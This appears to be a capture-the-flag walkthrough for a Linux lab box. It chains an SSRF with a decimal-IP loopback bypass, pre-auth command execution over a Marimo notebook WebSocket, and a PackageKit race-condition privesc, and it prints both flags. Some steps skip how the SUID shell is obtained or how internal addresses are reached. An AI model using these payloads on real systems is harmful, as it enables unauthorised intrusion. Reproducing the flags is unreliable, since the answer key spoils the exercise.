# BOX 03: WEBSHRINE - Walkthrough

Difficulty: MEDIUM
Target: 10.10.10.3
Type: Linux + Web

## Overview

A web application with SSRF vulnerability and pre-auth RCE via Marimo
notebook WebSocket. Based on the real HTB Cohort machine.

Attack chain: SSRF -> Internal Discovery -> WebSocket RCE -> PackageKit privesc

## Phase 1: RECON

**Goal:** Scan for open services.

**Command:**
```
nmap -sC -sV 10.10.10.3
```

**Expected output:**
```
PORT     STATE SERVICE  VERSION
22/tcp   open  ssh      OpenSSH 8.9p1
80/tcp   open  http     nginx 1.24.0
443/tcp  open  ssl/http nginx 1.24.0
```

---

## Phase 2: ENUM

**Goal:** Find SSRF and discover internal services.

**Step 1 - Explore the web app:**
```
curl http://10.10.10.3/
```

**Step 2 - Find the SSRF endpoint:**
```
curl -X POST -H "Content-Type: application/json" -d '{"url":"http://example.com"}' http://10.10.10.3/api/v1/auth/validate
```

**Step 3 - Bypass loopback filter with decimal IP:**
The server blocks 127.0.0.1 but decimal IP works:
```
2130706433 = 127.0.0.1
```

**Step 4 - Discover internal services:**
```
curl -X POST -H "Content-Type: application/json" -d '{"url":"http://2130706433:8888"}' http://10.10.10.3/api/v1/auth/validate
```

**Step 5 - Find the Host header:**
```
curl http://10.10.10.3/status
```

Look for: `Host: nb-1be3782a8afd3ad5.cohort.htb:8888`

---

## Phase 3: VULN_ASSESS

**Goal:** Identify Marimo version and WebSocket endpoint.

**Step 1 - Check Marimo version:**
```
curl http://2130706433:8888/api/version
```

**Result:** Version 0.20.4 (vulnerable to CVE-2026-39987)

**Step 2 - Find WebSocket endpoint:**
The Marimo notebook has a pre-auth WebSocket at `/terminal/ws`

---

## Phase 4: EXPLOIT

**Goal:** Exploit WebSocket RCE and capture user flag.

**Step 1 - Connect to WebSocket:**
```
wscat -c ws://10.10.10.3/terminal/ws
```

**Step 2 - Execute commands:**
Once connected, you can run commands:
```
id
whoami
cat /home/marimo/user.txt
```

**Flag:** `FLAG{ssrf_t0_rce_v14_w3bshr1n3}`

---

## Phase 5: PRIVESC

**Goal:** Exploit PackageKit to get root.

**Step 1 - Find SUID binaries:**
```
find / -perm -4000
```

**Step 2 - Check PackageKit version:**
```
dpkg -l | grep packagekit
```

**Vulnerable version:** PackageKit 1.2.8-2ubuntu1.2 (CVE-2026-41651)

**Step 3 - Exploit Pack2TheRoot:**
The race condition in PackageKit allows creating a SUID bash:
```
/tmp/.suid_bash -p
```

**Step 4 - Read root flag:**
```
cat /root/root.txt
```

**Flag:** `FLAG{p4ck4g3k1t_r4c3_t0_r00t}`

---

## Phase 6: REPORT

**Goal:** Document your findings.

```
notebook add "SSRF via /api/v1/auth/validate with decimal IP bypass"
notebook add "Marimo 0.20.4 pre-auth WebSocket RCE (CVE-2026-39987)"
notebook add "PackageKit race condition (CVE-2026-41651) for root"
```

---

## Key Concepts

- **SSRF:** Server-Side Request Forgery - making the server fetch internal URLs
- **Decimal IP:** 127.0.0.1 = 2130706433 (bypasses loopback filters)
- **WebSocket RCE:** Remote Code Execution through WebSocket connections
- **Race Condition:** Exploiting timing in PackageKit to create SUID binaries

## Summary

| Vulnerability | CVE | Impact | Fix |
|--------------|-----|--------|-----|
| SSRF | - | Internal service discovery | URL validation |
| WebSocket RCE | CVE-2026-39987 | Pre-auth code execution | Authentication |
| PackageKit Race | CVE-2026-41651 | Root privilege escalation | Update PackageKit |
